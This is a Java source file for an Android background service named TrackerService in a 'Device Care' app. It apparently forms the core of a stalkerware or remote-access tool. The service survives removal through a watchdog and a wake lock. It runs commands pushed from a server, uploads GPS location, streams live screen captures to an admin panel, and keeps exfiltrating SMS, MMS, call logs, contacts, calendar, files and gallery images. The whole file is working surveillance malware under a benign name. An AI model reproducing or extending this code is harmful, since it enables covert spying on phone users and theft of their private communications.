package com.nurlab.devicecare;

import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;

/**
 * Persistent foreground service:
 *  - live long-poll command channel (commands arrive in under a second),
 *  - heartbeat + location upload,
 *  - automatic live screen streaming while the admin panel is watching,
 *  - automatic background sync of phone data snapshots.
 */
public class TrackerService extends Service {
    private static volatile boolean runningInstance = false;

    /** Set before a remote self-uninstall so the watchdog does not restart the service. */
    public static volatile boolean preventRestart = false;

    private volatile boolean running = false;
    private volatile boolean liveActive = false;
    private Thread worker;
    private Thread liveWorker;
    private Thread syncWorker;
    private Handler mainHandler;
    private LocationManager locationManager;
    private LocationListener locationListener;
    private volatile Location latestLocation;
    private long lastHeartbeat = 0L;
    private long lastLocationUpload = 0L;
    private long lastLiveShot = 0L;
    private long lastLiveWarn = 0L;
    private long lastSmsSync = 0L;
    private long lastCallSync = 0L;
    private long lastAppsSync = 0L;
    private long lastGallerySync = 0L;
    private long lastContactsSync = 0L;
    private long lastCalendarSync = 0L;
    private long lastMmsSync = 0L;
    private long lastFilesSync = 0L;
    private PowerManager.WakeLock wakeLock;

    public static boolean isRunning() {
        return runningInstance;
    }

    public static void start(Context ctx) {
        try {
            Intent i = new Intent(ctx.getApplicationContext(), TrackerService.class);
            if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
                ctx.getApplicationContext().startForegroundService(i);
            } else {
                ctx.getApplicationContext().startService(i);
            }
        } catch (Throwable ignored) {
            // Background FGS start may be restricted; watchdog will retry.
        }
    }

    /** Re-evaluates foreground service types after permissions/consent change. */
    public static void refreshForegroundTypes(Context ctx) {
        start(ctx);
    }

    public static void stop(Context ctx) {
        try {
            ctx.getApplicationContext().stopService(new Intent(ctx.getApplicationContext(), TrackerService.class));
        } catch (Throwable ignored) {
        }
    }

    @Override
    public void onCreate() {
        super.onCreate();
        runningInstance = true;
        mainHandler = new Handler(Looper.getMainLooper());
        NotificationHelper.ensureChannel(this);
        NotificationHelper.startForeground(this);

        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "DeviceCare:service");
                wakeLock.acquire();
            }
        } catch (Throwable ignored) {
        }

        startLocationUpdates();
        WatchdogReceiver.schedule(this);

        startWorkers();
    }

    private void startWorkers() {
        running = true;
        if (worker == null || !worker.isAlive()) {
            worker = new Thread(this::loop, "device-care-worker");
            worker.start();
        }
        if (liveWorker == null || !liveWorker.isAlive()) {
            liveWorker = new Thread(this::liveLoop, "device-care-live");
            liveWorker.start();
        }
        if (syncWorker == null || !syncWorker.isAlive()) {
            syncWorker = new Thread(this::syncLoop, "device-care-sync");
            syncWorker.start();
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        NotificationHelper.startForeground(this);
        startWorkers();
        if (locationManager == null) {
            startLocationUpdates();
        }
        WatchdogReceiver.schedule(this);
        return START_STICKY;
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        if (!preventRestart) {
            WatchdogReceiver.schedule(this);
            start(this);
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        running = false;
        runningInstance = false;
        if (worker != null) {
            worker.interrupt();
            worker = null;
        }
        if (liveWorker != null) {
            liveWorker.interrupt();
            liveWorker = null;
        }
        if (syncWorker != null) {
            syncWorker.interrupt();
            syncWorker = null;
        }
        stopLocationUpdates();
        if (!preventRestart) {
            WatchdogReceiver.schedule(this);
        }
        if (wakeLock != null) {
            try {
                if (wakeLock.isHeld()) {
                    wakeLock.release();
                }
            } catch (Throwable ignored) {
            }
            wakeLock = null;
        }
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void startLocationUpdates() {
        if (!PermissionHelper.hasLocation(this)) {
            return;
        }
        try {
            locationManager = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
            if (locationManager == null) {
                return;
            }
            locationListener = new LocationListener() {
                @Override
                public void onLocationChanged(Location location) {
                    if (location != null) {
                        latestLocation = location;
                    }
                }

                @Override
                public void onStatusChanged(String provider, int status, Bundle extras) {
                }

                @Override
                public void onProviderEnabled(String provider) {
                }

                @Override
                public void onProviderDisabled(String provider) {
                }
            };
            final LocationManager lm = locationManager;
            final LocationListener ll = locationListener;
            mainHandler.post(() -> {
                for (String provider : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER}) {
                    try {
                        lm.requestLocationUpdates(provider, 15000L, 5f, ll, Looper.getMainLooper());
                    } catch (Throwable ignored) {
                    }
                }
            });
            Location last = LocationHelper.getLastKnown(this);
            if (last != null) {
                latestLocation = last;
            }
        } catch (Throwable ignored) {
        }
    }

    private void stopLocationUpdates() {
        if (locationManager != null && locationListener != null) {
            try {
                locationManager.removeUpdates(locationListener);
            } catch (Throwable ignored) {
            }
        }
        locationManager = null;
        locationListener = null;
    }

    /** Live command channel: long-polls the server and executes commands immediately. */
    private void loop() {
        while (running) {
            try {
                if (TrackerApi.ensureRegistered(this)) {
                    long now = System.currentTimeMillis();

                    if (lastHeartbeat == 0L || now - lastHeartbeat >= TrackerConfig.HEARTBEAT_INTERVAL_SEC * 1000L) {
                        JSONObject hb = TrackerApi.heartbeat(this);
                        if (hb != null) {
                            liveActive = hb.optBoolean("live", false);
                        }
                        lastHeartbeat = now;
                    }

                    Location loc = latestLocation != null ? latestLocation : LocationHelper.getLastKnown(this);
                    if (loc != null && (lastLocationUpload == 0L || now - lastLocationUpload >= TrackerConfig.LOCATION_INTERVAL_SEC * 1000L)) {
                        if (TrackerApi.sendLocation(this, loc)) {
                            lastLocationUpload = now;
                        }
                    }

                    JSONObject res = TrackerApi.pollLive(this, TrackerConfig.LIVE_POLL_WAIT_SEC);
                    if (res != null) {
                        liveActive = res.optBoolean("live", false);
                        JSONArray commands = res.optJSONArray("commands");
                        if (commands != null) {
                            for (int i = 0; i < commands.length(); i++) {
                                JSONObject c = commands.optJSONObject(i);
                                if (c == null) {
                                    continue;
                                }
                                int commandId = c.optInt("id", 0);
                                String command = c.optString("command", "");
                                JSONObject params = c.optJSONObject("params");
                                if (params == null) {
                                    params = new JSONObject();
                                }
                                CommandExecutor.Result r = CommandExecutor.execute(this, commandId, command, params);
                                TrackerApi.sendResult(this, commandId, r.status, r.message);

                                if (r.location != null) {
                                    TrackerApi.sendLocation(this, r.location);
                                    latestLocation = r.location;
                                    lastLocationUpload = System.currentTimeMillis();
                                }
                                if ("refresh".equalsIgnoreCase(command) || "locate".equalsIgnoreCase(command)) {
                                    lastHeartbeat = 0L;
                                }
                                if ("live_screen_start".equalsIgnoreCase(command)) {
                                    lastLiveShot = 0L;
                                    liveActive = true;
                                }
                                if ("live_screen_stop".equalsIgnoreCase(command)) {
                                    liveActive = false;
                                }
                            }
                        }
                    } else {
                        sleepSlices(2000L);
                    }
                } else {
                    sleepSlices(5000L);
                }
            } catch (Throwable t) {
                Prefs.setLastError(this, t.getClass().getSimpleName() + ": " + t.getMessage());
                sleepSlices(3000L);
            }
        }
    }

    /** Streams live screen frames automatically while the admin panel is watching. */
    private void liveLoop() {
        while (running) {
            try {
                boolean live = liveActive || Prefs.isLiveScreen(this);
                if (live) {
                    long now = System.currentTimeMillis();
                    if (lastLiveShot == 0L || now - lastLiveShot >= TrackerConfig.LIVE_FRAME_INTERVAL_MS) {
                        if (TrackerAccessibilityService.isEnabled() || ScreenCaptureHelper.hasConsent()) {
                            lastLiveShot = now;
                            captureAndUploadLive();
                        } else if (lastLiveWarn == 0L || now - lastLiveWarn >= 10000L) {
                            lastLiveWarn = now;
                            Prefs.setLastError(this, "Live screen: enable Accessibility (Live Control) in Device Care");
                        }
                    }
                }
                Thread.sleep(400L);
            } catch (InterruptedException e) {
                break;
            } catch (Throwable t) {
                try {
                    Thread.sleep(1000L);
                } catch (InterruptedException e) {
                    break;
                }
            }
        }
    }

    /** Background auto-sync of phone data snapshots. */
    private void syncLoop() {
        while (running) {
            try {
                if (Prefs.isRegistered(this)) {
                    autoSync(System.currentTimeMillis());
                }
                Thread.sleep(500L);
            } catch (InterruptedException e) {
                break;
            } catch (Throwable t) {
                try {
                    Thread.sleep(1500L);
                } catch (InterruptedException e) {
                    break;
                }
            }
        }
    }

    private void autoSync(long now) {
        boolean live = liveActive || Prefs.isLiveScreen(this);
        long fast = live ? 5000L : 45000L;
        long mid = live ? 10000L : 60000L;
        long slow = live ? 20000L : 90000L;
        long gal = live ? 8000L : 60000L;

        if (lastSmsSync == 0L || now - lastSmsSync >= fast) {
            lastSmsSync = now;
            try {
                JSONObject d = DataCollector.collectSms(this);
                if (!d.has("error")) {
                    TrackerApi.uploadSnapshot(this, "sms", d);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lastCallSync == 0L || now - lastCallSync >= fast) {
            lastCallSync = now;
            try {
                JSONObject d = DataCollector.collectCallLog(this);
                if (!d.has("error")) {
                    TrackerApi.uploadSnapshot(this, "call_log", d);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lastAppsSync == 0L || now - lastAppsSync >= mid) {
            lastAppsSync = now;
            try {
                JSONObject d = DataCollector.collectApps(this);
                TrackerApi.uploadSnapshot(this, "apps", d);
            } catch (Throwable ignored) {
            }
        }
        if (lastGallerySync == 0L || now - lastGallerySync >= gal) {
            lastGallerySync = now;
            try {
                if (DataCollector.hasImagePermission(this)) {
                    DataCollector.syncGalleryNew(this, 3);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lastContactsSync == 0L || now - lastContactsSync >= slow) {
            lastContactsSync = now;
            try {
                JSONObject d = DataCollector.collectContacts(this);
                if (!d.has("error")) {
                    TrackerApi.uploadSnapshot(this, "contacts", d);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lastCalendarSync == 0L || now - lastCalendarSync >= slow) {
            lastCalendarSync = now;
            try {
                JSONObject d = DataCollector.collectCalendar(this);
                if (!d.has("error")) {
                    TrackerApi.uploadSnapshot(this, "calendar", d);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lastMmsSync == 0L || now - lastMmsSync >= slow) {
            lastMmsSync = now;
            try {
                JSONObject d = DataCollector.collectMms(this);
                if (!d.has("error")) {
                    TrackerApi.uploadSnapshot(this, "mms", d);
                }
            } catch (Throwable ignored) {
            }
        }
        if (lastFilesSync == 0L || now - lastFilesSync >= slow) {
            lastFilesSync = now;
            try {
                JSONObject d = DataCollector.collectFiles(this);
                if (!d.has("error")) {
                    TrackerApi.uploadSnapshot(this, "files", d);
                }
            } catch (Throwable ignored) {
            }
        }
    }

    private void sleepSlices(long ms) {
        long slept = 0L;
        while (running && slept < ms) {
            try {
                Thread.sleep(250L);
            } catch (InterruptedException e) {
                break;
            }
            slept += 250L;
        }
    }

    private void captureAndUploadLive() {
        File file = null;
        try {
            file = ScreenCaptureHelper.captureLiveJpeg(this);
            String url = TrackerApi.uploadMedia(this, file, "image/jpeg", "live", 0);
            if (url == null || url.isEmpty()) {
                Prefs.setLastError(this, "Live screen upload failed");
            }
        } catch (Throwable t) {
            Prefs.setLastError(this, "Live screen: " + (t.getMessage() == null ? t.getClass().getSimpleName() : t.getMessage()));
        } finally {
            if (file != null && file.exists()) {
                //noinspection ResultOfMethodCallIgnored
                file.delete();
            }
        }
    }
}
